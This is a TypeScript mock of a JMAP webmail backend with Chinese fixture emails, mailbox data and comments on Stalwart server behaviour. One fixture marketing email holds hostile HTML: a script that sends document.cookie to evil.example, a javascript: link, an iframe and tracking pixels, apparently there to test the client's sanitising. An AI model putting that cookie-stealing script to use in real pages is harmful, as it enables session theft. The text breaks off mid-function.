/**
 * webmail 的 mock：让 /mail 下所有页面在 `npm run dev`（VITE_MOCK=true）下不接后端就能跑通。
 *
 * 覆盖：GET /mail/session、GET /mail/accounts、GET /mail/recipients、POST /mail/jmap、
 * POST /mail/blob/:accountId、GET /mail/blob/...、POST /maildomains/:id/check。
 * /maildomains 的列表由 pages/maildomain/maildomain.mock.ts 提供，这里**不重复注册**（固定路径先到先得）。
 * 收件人补全用 /mail/recipients（邮箱台账），不再借框架的 /users（那条要 user:list 权限）。
 *
 * 数据尽量贴近真实 JMAP 响应结构：list / notFound / state / queryState / position / total /
 * methodResponses / created / updated / destroyed / notCreated。
 */
import { defineMock, genId, mockError } from '@/framework/request/mock'
import type { Email, EmailAddress, Id, JmapRequest, JmapResponse, Mailbox, VacationResponse } from './api'
import { hasKeyword, KW_SEEN } from './keywords'

const ACCOUNT_ID = 'acct-nexmail-1'
const BASE = '/api/v1'
const NOW = Date.parse('2026-03-20T09:30:00.000Z')

const iso = (offsetMs: number) => new Date(NOW - offsetMs).toISOString()

/**
 * 落库形式的关键字表：真机实测 Stalwart 把系统关键字存成 `$xxx`（写 `\Seen` 读回 `$seen`），
 * 而且 `Email/set.update.keywords` 是**整体替换**、`mailboxIds` 也是。
 * mock 要是继续按「合并 + 保留 `\Seen`」演，界面在 mock 下一切正常、上真机就变成
 * 「所有信都是未读、点标星会把已读洗掉」——这份 mock 是第二个契约，它得跟着服务器变。
 */
const STORED_FORM: Record<string, string> = {
  '\\Seen': '$seen',
  '\\Flagged': '$flagged',
  '\\Answered': '$answered',
  '\\Forwarded': '$forwarded',
  '\\Draft': '$draft',
}

function storedKeywords(kw: Record<string, boolean | null | undefined> | undefined): Record<string, boolean> {
  const out: Record<string, boolean> = {}
  for (const [name, on] of Object.entries(kw ?? {})) {
    if (on !== true) continue
    out[STORED_FORM[name] ?? name] = true
  }
  return out
}

/** 服务器不认识的 Email/query 筛选条件名——mock 用它把同一堵墙演出来。 */
class UnsupportedFilterError extends Error {
  constructor(readonly filterName: string) {
    super(`unsupportedFilter: ${filterName}`)
  }
}

const MB = {
  inbox: 'mb-inbox',
  sent: 'mb-sent',
  drafts: 'mb-drafts',
  trash: 'mb-trash',
  junk: 'mb-junk',
  archive: 'mb-archive',
  projects: 'mb-projects',
}

const mailboxes: Mailbox[] = [
  { id: MB.inbox, name: 'Inbox', role: 'inbox', sortOrder: 1, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems', 'mayAddRemoveMailboxToEmail'], isSubscribed: true },
  { id: MB.sent, name: 'Sent', role: 'sent', sortOrder: 2, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems', 'mayAddRemoveMailboxToEmail'], isSubscribed: true },
  { id: MB.drafts, name: 'Drafts', role: 'drafts', sortOrder: 3, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems', 'mayAddRemoveMailboxToEmail'], isSubscribed: true },
  { id: MB.archive, name: 'Archive', role: 'archive', sortOrder: 4, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems'], isSubscribed: true },
  { id: MB.junk, name: 'Junk Mail', role: 'junk', sortOrder: 5, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems'], isSubscribed: true },
  { id: MB.trash, name: 'Trash', role: 'trash', sortOrder: 6, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems', 'mayDestroy'], isSubscribed: true },
  { id: MB.projects, name: '项目评审', role: null, parentId: MB.inbox, sortOrder: 7, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems'], isSubscribed: true },
]

const people = {
  me: { name: '我 · 张伟', email: 'zhangwei@nexmail.dev' } as EmailAddress,
  li: { name: '李晓玲', email: 'lixl@nexmail.dev' } as EmailAddress,
  wang: { name: '王芳', email: 'wangfang@nexmail.dev' } as EmailAddress,
  qa: { name: '测试组', email: 'qa@nexmail.dev' } as EmailAddress,
  vendor: { name: 'Stalwart Support', email: 'support@stalwart.example' } as EmailAddress,
  marketing: { name: 'Newsletter', email: 'news@marketing.example' } as EmailAddress,
  external: { name: 'Chen (外部)', email: 'chen@partner.example' } as EmailAddress,
}

interface MockEmail extends Email {
  /** mock 内部用：正文部件与 bodyValues 一起维护 */
  _textValue: string
  _htmlValue: string
}

function email(o: {
  id: Id
  thread: Id
  box: Id
  from: EmailAddress
  to: EmailAddress[]
  cc?: EmailAddress[]
  subject: string
  agoMin: number
  text: string
  html: string
  seen?: boolean
  flagged?: boolean
  answered?: boolean
  refs?: string[]
  inReplyTo?: string[]
  attachments?: Array<{ blobId: string; type: string; name: string; size: number }>
  inline?: Array<{ blobId: string; cid: string; type: string; name: string; size: number }>
}): MockEmail {
  const at = iso(o.agoMin * 60_000)
  const textPartId = `${o.id}-text`
  const htmlPartId = `${o.id}-html`
  const att = o.attachments ?? []
  const inline = o.inline ?? []
  return {
    id: o.id,
    threadId: o.thread,
    mailboxIds: { [o.box]: true },
    messageId: [`<${o.id}@nexmail.dev>`],
    inReplyTo: o.inReplyTo ?? [],
    references: o.refs ?? [],
    from: [o.from],
    to: o.to,
    cc: o.cc ?? [],
    subject: o.subject,
    receivedAt: at,
    sentAt: at,
    size: o.text.length + o.html.length + att.reduce((s, a) => s + a.size, 0) + 512,
    keywords: storedKeywords({ '\\Seen': o.seen !== false, '\\Flagged': !!o.flagged, ...(o.answered ? { '\\Answered': true } : {}) }),
    textBody: [{ partId: textPartId, blobId: `blob-${o.id}-text`, size: o.text.length, type: 'text/plain' }],
    htmlBody: [{ partId: htmlPartId, blobId: `blob-${o.id}-html`, size: o.html.length, type: 'text/html' }],
    attachments: [...att, ...inline].map((a) => ({ ...a, cid: (a as { cid?: string }).cid ?? null })),
    bodyStructure: {
      blobId: '',
      size: 0,
      type: 'multipart/alternative',
      partId: null,
      subParts: [
        { partId: textPartId, blobId: `blob-${o.id}-text`, size: o.text.length, type: 'text/plain' },
        { partId: htmlPartId, blobId: `blob-${o.id}-html`, size: o.html.length, type: 'text/html' },
        ...att.map((a) => ({ ...a, partId: `${o.id}-${a.blobId}` })),
      ],
    },
    bodyValues: {
      [textPartId]: { partId: textPartId, value: o.text },
      [htmlPartId]: { partId: htmlPartId, value: o.html },
    },
    _textValue: o.text,
    _htmlValue: o.html,
  }
}

const TRACKING_PX = 'https://track.marketing.example/open?msg=7712&u=zhangwei'

let emails: MockEmail[] = [
  email({
    id: 'em-1001',
    thread: 'th-9001',
    box: MB.inbox,
    from: people.li,
    to: [people.me],
    cc: [people.wang],
    subject: 'Q1 版本排期确认',
    agoMin: 70,
    seen: false,
    text: '张伟你好，\n\n附件是 Q1 的排期表，麻烦在周五前确认。\n\n—— 晓玲',
    html: '<p>张伟你好，</p><p>附件是 <b>Q1 的排期表</b>，麻烦在<b>周五前</b>确认。</p><p>—— 晓玲</p>',
    attachments: [{ blobId: 'blob-q1-plan', type: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', name: 'Q1-plan.xlsx', size: 48_213 }],
  }),
  email({
    id: 'em-1002',
    thread: 'th-9001',
    box: MB.inbox,
    from: people.me,
    to: [people.li],
    subject: 'Re: Q1 版本排期确认',
    agoMin: 45,
    inReplyTo: ['<em-1001@nexmail.dev>'],
    refs: ['<em-1001@nexmail.dev>'],
    text: '收到，我看下模块三的时间点。',
    html: '<div>收到，我看下模块三的时间点。</div><blockquote style="color:#666">晓玲 写道：附件是 Q1 的排期表……</blockquote>',
  }),
  email({
    id: 'em-1003',
    thread: 'th-9001',
    box: MB.inbox,
    from: people.wang,
    to: [people.me, people.li],
    subject: 'Re: Q1 版本排期确认',
    agoMin: 20,
    flagged: true,
    inReplyTo: ['<em-1002@nexmail.dev>'],
    refs: ['<em-1001@nexmail.dev>', '<em-1002@nexmail.dev>'],
    text: '模块三建议顺延一周，测试组人力不够。',
    html: '<p>模块三建议<b>顺延一周</b>，测试组人力不够。</p><img src="' + TRACKING_PX + '" alt="">',
  }),
  email({
    id: 'em-1004',
    thread: 'th-9002',
    box: MB.inbox,
    from: people.vendor,
    to: [people.me],
    subject: 'Your JMAP server report (March)',
    agoMin: 130,
    seen: false,
    text: 'Your server ran for 30 days without errors.\nView details at https://stalwart.example/report',
    html:
      '<h2>Monthly report</h2><p>Your server ran for <span style="color:crimson">30 days</span> without errors.</p>' +
      '<p><a href="https://stalwart.example/report">View details</a></p>' +
      '<img src="https://cdn.marketing.example/logo.png" srcset="https://cdn.marketing.example/logo2x.png 2x" alt="logo">',
  }),
  email({
    id: 'em-1005',
    thread: 'th-9003',
    box: MB.inbox,
    from: people.marketing,
    to: [people.me],
    subject: '【推广】五分钟学会邮件自动化',
    agoMin: 200,
    seen: false,
    text: '点击阅读完整版。',
    html:
      '<div style="position:fixed;inset:0"><img src="' + TRACKING_PX + '" alt="px"><a href="javascript:alert(1)">立即查看</a></div>' +
      '<iframe src="https://evil.example/track"></iframe><script>fetch("https://evil.example/steal?c="+document.cookie)</script>',
  }),
  email({
    id: 'em-1006',
    thread: 'th-9004',
    box: MB.projects,
    from: people.external,
    to: [people.me],
    subject: '外部合作方：接口联调时间',
    agoMin: 300,
    text: '下周二上午 10 点联调，麻烦准备测试账号。',
    html: '<p>下周二上午 10 点联调，麻烦准备<b>测试账号</b>。</p>',
    attachments: [{ blobId: 'blob-api-doc', type: 'application/pdf', name: 'api-spec.pdf', size: 231_004 }],
  }),
  email({
    id: 'em-1007',
    thread: 'th-9004',
    box: MB.projects,
    from: people.qa,
    to: [people.me],
    subject: 'Re: 外部合作方：接口联调时间',
    agoMin: 320,
    inReplyTo: ['<em-1006@nexmail.dev>'],
    refs: ['<em-1006@nexmail.dev>'],
    text: '测试账号我来准备。',
    html: '<p>测试账号我来准备。</p>',
  }),
  email({
    id: 'em-1008',
    thread: 'th-9005',
    box: MB.inbox,
    from: { name: 'IT 帮助台', email: 'helpdesk@nexmail.dev' },
    to: [people.me],
    subject: '邮件客户端需要更新口令',
    agoMin: 500,
    text: '社区版每个邮箱只有一把口令：在后台「邮箱账号」页重置口令后，请在所有客户端里换成新口令。',
    html: '<p>社区版每个邮箱只有一把口令：在后台<b>「邮箱账号」</b>页重置口令后，请在所有客户端里换成新口令。</p>',
  }),
  email({
    id: 'em-1009',
    thread: 'th-9006',
    box: MB.inbox,
    from: { name: '安全告警', email: 'norep...@alert' },
    to: [people.me],
    subject: '【告警】DKIM DNSKEY 解析超时',
    agoMin: 900,
    seen: false,
    text: 'selector=mx 的 DKIM 记录在 5 秒内没有解析结果。',
    html: '<p>selector=<code>mx</code> 的 DKIM 记录在 5 秒内没有解析结果。</p>',
  }),
  email({
    id: 'em-1010',
    thread: 'th-9007',
    box: MB.inbox,
    from: people.li,
    to: [people.me],
    subject: '',
    agoMin: 1_500,
    seen: false,
    text: '（无主题的一条留言）',
    html: '<p>（无主题的一条留言）</p>',
  }),
  email({
    id: 'em-2001',
    thread: 'th-8001',
    box: MB.sent,
    from: people.me,
    to: [people.li],
    subject: '本周三评审材料',
    agoMin: 180,
    text: '材料见附件。',
    html: '<p>材料见附件。</p>',
    attachments: [{ blobId: 'blob-review', type: 'application/pdf', name: 'review.pdf', size: 120_400 }],
  }),
  email({
    id: 'em-2002',
    thread: 'th-8002',
    box: MB.sent,
    from: people.me,
    to: [people.external],
    subject: 'Re: 外部合作方：接口联调时间',
    agoMin: 260,
    text: '好的，周二 10 点。',
    html: '<p>好的，周二 10 点。</p>',
    inReplyTo: ['<em-1006@nexmail.dev>'],
    refs: ['<em-1006@nexmail.dev>'],
  }),
  email({
    id: 'em-3001',
    thread: 'th-7001',
    box: MB.drafts,
    from: people.me,
    to: [people.wang],
    subject: '草稿：关于测试人力',
    agoMin: 90,
    text: '（还没写完）',
    html: '<p>（还没写完）</p>',
    seen: true,
  }),
  email({
    id: 'em-4001',
    thread: 'th-6001',
    box: MB.trash,
    from: people.marketing,
    to: [people.me],
    subject: '限时优惠',
    agoMin: 4_000,
    text: '已在垃圾邮件里',
    html: '<p>已在垃圾邮件里</p><img src="https://track.marketing.example/px.gif" alt="">',
  }),
  email({
    id: 'em-5001',
    thread: 'th-5001',
    box: MB.archive,
    from: people.vendor,
    to: [people.me],
    subject: '归档：二月上线记录',
    agoMin: 8_000,
    text: '二月共发布 4 次，无回滚。',
    html: '<p>二月共发布 4 次，无回滚。</p>',
  }),
]

// 实测 Stalwart 0.16.26：休假回复是**单对象**，id 固定是 `singleton`（不是 'vacation'），
// 字段只有 isEnabled/fromDate/toDate/subject/textBody/htmlBody（没有 fromName，也没有 days）。
let vacation: VacationResponse = {
  id: 'singleton',
  isEnabled: false,
  fromDate: null,
  toDate: null,
  subject: '不在办公室',
  textBody: '我目前正在休假，回来后尽快回复。',
}

let stateSeq = 0
const nextState = () => `s${(stateSeq += 1)}`
let mailboxesState = nextState()
let emailState = nextState()

const strip = (e: MockEmail, props: string[]): Record<string, unknown> => {
  const out: Record<string, unknown> = {}
  for (const p of props) {
    // 注意：`preview` **不是 JMAP 的 Email 属性**，实测 Stalwart 对请求里的 `preview`
    // 什么都不返回（未知 properties 按规范被忽略）。这一行是 mock 自己造的，只为让开发期
    // 看得到摘要；真机上这一列是空的。别把它当成「服务器会给摘要」的依据。
    if (p === 'preview') out.preview = (e._textValue ?? '').slice(0, 160)
    else if (p in e) out[p] = (e as unknown as Record<string, unknown>)[p]
  }
  out.id = e.id
  return out
}

const alive = (id: Id) => emails.find((e) => e.id === id)

/* ---------------------------- JMAP 方法分发 ---------------------------- */

function methodError(type: string, status = 400): Record<string, unknown> {
  return { type, status }
}

function dispatch(method: string, args: Record<string, unknown>): Record<string, unknown> {
  const accountId = String(args.accountId ?? ACCOUNT_ID)
  if (accountId !== ACCOUNT_ID) return methodError('urn:ietf:params:jmap:core:wouldNotBeDoableToString')

  switch (method) {
    case 'Mailbox/get': {
      const props = (args.properties as string[] | undefined) ?? ['id', 'name', 'role', 'parentId', 'sortOrder', 'totalEmails', 'unreadEmails']
      refreshCounters()
      return {
        accountId,
        state: mailboxesState,
        list: mailboxes.map((mb) => {
          const src = mb as unknown as Record<string, unknown>
          const o: Record<string, unknown> = { id: mb.id }
          for (const p of props) if (p in src) o[p] = src[p]
          return o
        }),
        notFound: [],
      }
    }
    case 'Mailbox/changes': {
      return { accountId, oldState: String(args.sinceState ?? mailboxesState), newState: mailboxesState, created: [], updated: [], destroyed: [] }
    }
    case 'Mailbox/query': {
      const filter = (args.filter ?? {}) as Record<string, unknown>
      let list = mailboxes.slice()
      if (filter.role) list = list.filter((mb) => mb.role === filter.role)
      if (filter.name) list = list.filter((mb) => mb.name.toLowerCase().includes(String(filter.name).toLowerCase()))
      if (filter.parentId) list = list.filter((mb) => mb.parentId === filter.parentId)
      return { accountId, queryState: mailboxesState, total: list.length, position: 0, ids: list.map((mb) => mb.id), canCalculateUpdatesFromResult: false }
    }
    case 'Mailbox/set': {
      // 实测：顶层 `updateEmails` 服务器**根本不认**，照旧回 ok 且 oldState==newState、
      // 一封都没动。mock 必须演成一样，否则「移动」这种写法在本地永远测不出问题。
      const ignoredTopLevel = args.updateEmails as Record<string, Id[]> | undefined
      const update = args.update as Record<string, Record<string, unknown>> | undefined
      const notUpdated: Record<string, unknown> = {}
      if (update) {
        for (const [id, patch] of Object.entries(update)) {
          const mb = mailboxes.find((x) => x.id === id)
          if (!mb) continue
          // 这三个级联属性真机一律拒（invalidProperties，键在 notUpdated 里、按邮箱 id 键）
          const bad = ['updateEmails', 'addEmails', 'removeEmails'].filter((k) => patch[k] !== undefined)
          if (bad.length > 0) {
            notUpdated[id] = { type: 'invalidProperties', description: 'Invalid property or value.', properties: bad }
            const rest = { ...patch }
            for (const k of bad) delete rest[k]
            if (Object.keys(rest).length > 0) Object.assign(mb, rest)
            continue
          }
          Object.assign(mb, patch)
        }
        mailboxesState = nextState()
      }
      if (ignoredTopLevel) {
        return { accountId, oldState: mailboxesState, newState: mailboxesState, created: {}, updated: {}, destroyed: [], notCreated: {}, notDestroyed: [] }
      }
      const created: Record<string, unknown> = {}
      const create = args.create as Record<string, Record<string, unknown>> | undefined
      if (create) {
        for (const [cid, body] of Object.entries(create)) {
          const id = `mb-${genId().slice(-8)}`
          mailboxes.push({ ...(body as unknown as Mailbox), id })
          created[cid] = { id }
        }
        mailboxesState = nextState()
      }
      return { accountId, oldState: mailboxesState, newState: mailboxesState, created, updated: {}, notUpdated, destroyed: [], notCreated: {}, notDestroyed: [] }
    }
    case 'Email/query': {
      const res = queryEmails(args)
      return res
    }
    case 'Email/queryChanges': {
      const res = queryEmails(args) as { ids: Id[]; queryState: string }
      return { accountId, oldQueryState: String(args.sinceQueryState ?? ''), newQueryState: res.queryState, removed: [], added: [], updated: [] }
    }
    case 'Email/get': {
      const ids = (args.ids as Id[] | null) ?? []
      const props = (args.properties as string[] | undefined) ?? []
      const wantBody = args.fetchBodyValues !== false && args.fetchAllBodyValues !== false ? true : !!args.fetchAllBodyValues
      const list: Record<string, unknown>[] = []
      const notFound: Id[] = []
      for (const id of ids) {
        const e = alive(id)
        if (!e) {
          notFound.push(id)
          continue
        }
        const obj = props.length ? strip(e, props) : strip(e, Object.keys(e).filter((k) => !k.startsWith('_')))
        if (!wantBody) delete obj.bodyValues
        else if (typeof args.maxBodyValueBytes === 'number') {
          // 真机语义：`maxBodyValueBytes` 是「每个正文部件最多回这么多字节」，给 0 就是什么都不回。
          // mock 原先完全不理这个参数，于是「读者拿不到正文」这一类错在开发态根本看不见
          // （客户端默认就发过 0，见 jmap.ts 的 getEmails）。
          const cap = Math.max(0, Math.floor(args.maxBodyValueBytes))
          const bv = obj.bodyValues as Record<string, { partId?: string; value?: string }> | undefined
          if (bv) {
            const enc = new TextEncoder()
            const dec = new TextDecoder('utf-8', { fatal: false })
            const cut: Record<string, { partId?: string; value: string }> = {}
            for (const [k, v] of Object.entries(bv)) cut[k] = { ...v, value: dec.decode(enc.encode(v.value ?? '').slice(0, cap)) }
            obj.bodyValues = cut
          }
        }
        list.push(obj)
      }
      return { accountId, using: args.using ?? [], state: emailState, list, notFound }
    }
    case 'Email/changes': {
      return { accountId, oldState: String(args.sinceState ?? emailState), newState: emailState, created: [], updated: [], destroyed: [] }
    }
    case 'Email/set': {
      return setEmail(args, accountId)
    }
    case 'Thread/get': {
      const ids = (args.ids as Id[] | null) ?? []
      const list: Record<string, unknown>[] = []
      const notFound: Id[] = []
      for (const id of ids) {
        const group = emails.filter((e) => e.threadId === id).sort((a, b) => Date.parse(a.receivedAt ?? '') - Date.parse(b.receivedAt ?? ''))
        if (group.length === 0) notFound.push(id)
        else list.push({ id, emailIds: group.map((e) => e.id) })
      }
      return { accountId, state: emailState, list, notFound }
    }
    case 'Thread/changes': {
      return { accountId, oldState: emailState, newState: emailState, created: [], updated: [], destroyed: [] }
    }
    case 'Identity/get': {
      // 与真上游一致：主地址之外，每个别名也是一个 Identity（否则「用别名发信」在 mock 里练不到）。
      return {
        accountId,
        state: mailboxesState,
        list: [
          { id: 'id-default', name: people.me.name, email: people.me.email, replyTo: [], textSignature: '<p>张伟 · NexAdmin</p>', htmlSignature: true },
          { id: 'id-alias', name: people.me.name, email: 'zhangwei.alias@nexmail.dev', replyTo: [], textSignature: '', htmlSignature: false },
        ],
        notFound: [],
      }
    }
    case 'VacationResponse/get': {
      return { accountId, state: mailboxesState, list: [vacation] }
    }
    case 'VacationResponse/set': {
      const create = args.create as Record<string, Partial<VacationResponse>> | undefined
      const update = args.update as Record<string, Partial<VacationResponse>> | undefined
      const created: Record<string, unknown> = {}
      if (create) {
        for (const [cid, body] of Object.entries(create)) {
          vacation = { ...vacation, ...body, id: 'singleton' }
          created[cid] = { id: 'singleton' }
        }
      }
      const updated: Record<string, unknown> = {}
      const notUpdated: Record<string, unknown> = {}
      if (update) {
        for (const [id, body] of Object.entries(update)) {
          if (id !== vacation.id) {
            // 实测：对象级的错不会让方法失败，而是躺在 notUpdated 里按那个 id 键。
            // 之前这里是 `continue`——写错 id 的客户端在 mock 下静默“成功”，真机才知道没写进去。
            notUpdated[id] = { type: 'notFound' }
            continue
          }
          vacation = { ...vacation, ...body }
          // 实测成功形态：`updated:{singleton:null}`——值是 null 而不是对象。
          // mock 若这里给 true，前端「按键判定」的写法在开发态就练不到（真机上一片成功会被读成失败）。
          updated[id] = null
        }
      }
      return { accountId, oldState: mailboxesState, newState: nextState(), created, updated, destroyed: [], notCreated: {}, notUpdated, notDestroyed: [] }
    }
    case 'EmailSubmission/get': {
      return { accountId, state: emailState, list: [], notFound: [] }
    }
    case 'EmailSubmission/set': {
      return submissionSet(args, accountId)
    }
    case 'Core/echo': {
      return args
    }
    default:
      return methodError('serverError')
  }
}

function refreshCounters() {
  for (const mb of mailboxes) {
    const inBox = emails.filter((e) => e.mailboxIds?.[mb.id])
    mb.totalEmails = inBox.length
    mb.unreadEmails = inBox.filter((e) => !hasKeyword(e.keywords, KW_SEEN)).length
    const threads = new Set(inBox.map((e) => e.threadId))
    mb.totalThreads = threads.size
    mb.unreadThreads = new Set(inBox.filter((e) => !hasKeyword(e.keywords, KW_SEEN)).map((e) => e.threadId)).size
  }
}

function queryEmails(args: Record<string, unknown>) {
  const filter = (args.filter ?? {}) as Record<string, unknown>
  const position = Number(args.position ?? 0)
  const limit = Number(args.limit ?? 20)
  const collapse = args.collapseThreads !== false

  // 实测：这些条件名 Stalwart 一个都不认，直接回方法层 `unsupportedFilter`（整条 query 没结果）。
  // 写成「不认识就当没写」的宽容 mock 会让 bug 一路活到真机，所以这里照服务器一样拒。
  for (const bad of ['unseen', 'flagged', 'attached', 'isUnread', 'keywords', 'NOT']) {
    if (filter[bad] !== undefined) throw new UnsupportedFilterError(bad)
  }

  let list = emails.filter((e) => (filter.inMailbox ? !!e.mailboxIds?.[String(filter.inMailbox)] : true))
  if (Array.isArray(filter.inMailboxOtherThan)) {
    const skip = new Set(filter.inMailboxOtherThan.map(String))
    list = list.filter((e) => !Object.keys(e.mailboxIds ?? {}).some((k) => skip.has(k)))
  }
  if (typeof filter.hasKeyword === 'string') list = list.filter((e) => hasKeyword(e.keywords, filter.hasKeyword as string))
  if (typeof filter.notKeyword === 'string') list = list.filter((e) => !hasKeyword(e.keywords, filter.notKeyword as string))
  if (filter.hasAttachment === true) list = list.filter((e) => (e.attachments ?? []).length > 0)
  if (filter.hasAttachment === false) list = list.filter((e) => (e.attachments ?? []).length === 0)
  if (filter.inThread) list = list.filter((e) => e.threadId === String(filter.inThread))
  const kw = String(filter.text ?? filter.body ?? filter.subject ?? '').trim().toLowerCase()
  if (kw) {
    list = list.filter((e) => `${e.subject ?? ''} ${e._textValue ?? ''} ${e._htmlValue ?? ''}`.toLowerCase().includes(kw))
  }
  if (filter.from) {
    const f = String(filter.from).toLowerCase()
    list = list.filter((e) => (e.from ?? []).some((a) => `${a.name ?? ''} ${a.email ?? ''}`.toLowerCase().includes(f)))
  }
  if (filter.to) {
    const f = String(filter.to).toLowerCase()
    list = list.filter((e) => (e.to ?? []).some((a) => `${a.name ?? ''} ${a.email ?? ''}`.toLowerCase().includes(f)))
  }
  if (filter.after) list = list.filter((e) => Date.parse(e.receivedAt ?? '') >= Date.parse(String(filter.after)))
  if (filter.before) list = list.filter((e) => Date.parse(e.receivedAt ?? '') <= Date.parse(String(filter.before)))

  list.sort((a, b) => Date.parse(b.receivedAt ?? '') - Date.parse(a.receivedAt ?? ''))

  if (collapse) {
    const seen = new Set<string>()
    list = list.filter((e) => {
      const key = String(e.threadId ?? e.id)
      if (seen.has(key)) return false
      seen.add(key)
      return true
    })
  }

  const total = list.length
  const page = list.slice(position, position + limit)
  return {
    accountId: String(args.accountId ?? ACCOUNT_ID),
    queryState: emailState,
    total,
    position,
    canCalculateUpdatesFromResult: false,
    ids: page.map((e) => e.id),
  }
}

function setEmail(args: Record<string, unknown>, accountId: Id) {
  const oldState = emailState
  // ifInState 乐观并发：状态不是最新就整次拒绝（与 Stalwart 的 stateMismatch 一致）
  const ifInState = args.ifInState as string | null | undefined
  if (ifInState && ifInState !== emailState) {
    const ids = Object.keys((args.update ?? args.create ?? {}) as Record<string, unknown>)
    const fail = { type: 'urn:ietf:params:jmap:core:stateMismatch', canCall: ['Email/get'] }
    const notUpdated: Record<string, unknown> = {}
    const notCreated: Record<string, unknown> = {}
    for (const id of ids) {
      if (args.update) notUpdated[id] = fail
      else notCreated[id] = fail
    }
    return { accountId, oldState, newState: emailState, created: {}, updated: {}, destroyed: [], notCreated, notUpdated, canCall: ['Email/get'] }
  }
  const created: Record<string, unknown> = {}
  const updated: Record<string, unknown> = {}
  // 实测：对象级失败只能放 notUpdated；放进 updated 就等于 mock 比真机宽松，
  // 前端「按 updated 的键判成功」的写法在开发态永远练不到真机那条路径。
  const notUpdated: Record<string, unknown> = {}
  const destroyed: Id[] = []
  const notCreated: Record<string, unknown> = {}
  const notDestroyed: Id[] = []

  const create = args.create as Record<string, Record<string, unknown>> | undefined
  if (create) {
    for (const [cid, body] of Object.entries(create)) {
      const id = `em-${genId().slice(-10)}`
      const clientValues = (body.bodyValues as Record<string, { value?: string }> | undefined) ?? {}
      const textValue = String(clientValues['alt-text']?.value ?? '')
      const htmlValue = String(clientValues['alt-html']?.value ?? '')
      const e = email({
        id,
        thread: String(body.threadId ?? `th-${id}`),
        box: Object.keys((body.mailboxIds ?? {}) as Record<string, boolean>)[0] ?? MB.drafts,
        from: (body.from as EmailAddress[])?.[0] ?? people.me,
        to: (body.to as EmailAddress[]) ?? [],
        cc: (body.cc as EmailAddress[]) ?? [],
        subject: String(body.subject ?? ''),
        agoMin: Math.max(1, Math.round((Date.now() - NOW) / 60_000) || 1),
        text: textValue,
        html: htmlValue,
        seen: true,
        inReplyTo: (body.inReplyTo as string[]) ?? [],
        refs: (body.references as string[]) ?? [],
        attachments: ((body.bodyStructure as { parts?: Array<Record<string, unknown>> } | undefined)?.parts ?? [])
          .filter((p) => p.type && !String(p.type).startsWith('multipart') && !String(p.type).startsWith('text'))
          .map((p) => ({ blobId: String(p.blobId), type: String(p.type), name: String(p.name ?? 'attachment'), size: Number(p.size ?? 0) })),
      })
      e.keywords = storedKeywords({ ...(e.keywords ?? {}), ...((body.keywords as Record<string, boolean> | undefined) ?? {}) })
      e.receivedAt = new Date().toISOString()
      e.sentAt = e.receivedAt
      // 保留客户端给的 partId：真实服务器不会替正文部件重新编号
      const bv = body.bodyValues as Record<string, { partId?: string; value?: string }> | undefined
      if (bv) {
        const values: Record<string, { partId: string; value: string }> = {}
        const t = bv['alt-text']
        const h = bv['alt-html']
        if (t) {
          e.textBody = [{ partId: t.partId ?? 'alt-text', blobId: `blob-${e.id}-text`, size: (t.value ?? '').length, type: 'text/plain' }]
          values[t.partId ?? 'alt-text'] = { partId: t.partId ?? 'alt-text', value: t.value ?? '' }
          e._textValue = t.value ?? ''
        }
        if (h) {
          e.htmlBody = [{ partId: h.partId ?? 'alt-html', blobId: `blob-${e.id}-html`, size: (h.value ?? '').length, type: 'text/html' }]
          values[h.partId ?? 'alt-html'] = { partId: h.partId ?? 'alt-html', value: h.value ?? '' }
          e._htmlValue = h.value ?? ''
        }
        e.bodyValues = values
      }
      emails = [e, ...emails]
      // 同批次里后一个方法调用可以用 `#cid` 引用这个新建对象（EmailSubmission/set 就这么引用草稿）
      lastCreatedDraftIds[cid] = id
      created[cid] = { id, threadId: e.threadId, keywords: e.keywords }
    }
  }

  const update = args.update as Record<string, Record<string, unknown>> | undefined
  if (update) {
    for (const [id, patch] of Object.entries(update)) {
      const e = alive(id)
      if (!e) {
        notUpdated[id] = { type: 'notFound' }
        continue
      }
      if (patch.keywords) {
        // 实测：Stalwart 对 keywords 是**整体替换**（发半张表就把其余关键字抹掉），
        // 并且落库成 `$xxx` 形式。之前这里演的是合并语义，于是「点已读顺手取消标星」
        // 这种真机行为在 mock 下永远测不出来——现在照服务器改。
        e.keywords = storedKeywords(patch.keywords as Record<string, boolean | null>)
      }
      if (patch.mailboxIds) {
        const wanted = patch.mailboxIds as Record<string, boolean>
        // 同样是整体替换，且实测 `{a:false,b:true}` 的结果是 `{b:true}`：false 不留在表里
        e.mailboxIds = Object.fromEntries(Object.entries(wanted).filter(([, on]) => on === true))
      }
      if (patch.subject !== undefined) e.subject = String(patch.subject)
      const patchBV = patch.bodyValues as Record<string, { partId?: string; value?: string }> | undefined
      if (patchBV) {
        e.bodyValues = e.bodyValues ?? {}
        for (const [pid, v] of Object.entries(patchBV)) {
          const value = String(v?.value ?? '')
          const key = v?.partId ?? pid
          e.bodyValues[key] = { partId: key, value }
          if (e.textBody?.some((part) => part.partId === key)) e._textValue = value
          if (e.htmlBody?.some((part) => part.partId === key)) e._htmlValue = value
        }
      }
      // 实测成功形态：updated 的键存在即算成功，值是 null（不是 true、不是对象）
      updated[id] = null
    }
  }

  const destroy = args.destroy as Id[] | undefined
  if (destroy?.length) {
    for (const id of destroy) {
      if (!alive(id)) {
        notDestroyed.push(id)
        continue
      }
      emails = emails.filter((e) => e.id !== id)
      destroyed.push(id)
    }
  }

  if (Object.keys(created).length || Object.keys(updated).length || destroyed.length) emailState = nextState()
  return {
    accountId,
    oldState,
    newState: emailState,
    created,
    updated,
    destroyed,
    notCreated,
    notUpdated,
    notDestroyed,
  }
}

/** 发送：EmailSubmission/set.create，draftId 允许是 `#创建id` 引用 */
function submissionSet(args: Record<string, unknown>, accountId: Id) {
  const oldState = emailState
  const created: Record<string, unknown> = {}
  const notCreated: Record<string, unknown> = {}
  const create = args.create as Record<string, { identityId?: Id; emailId?: string; threadId?: Id | null }> | undefined
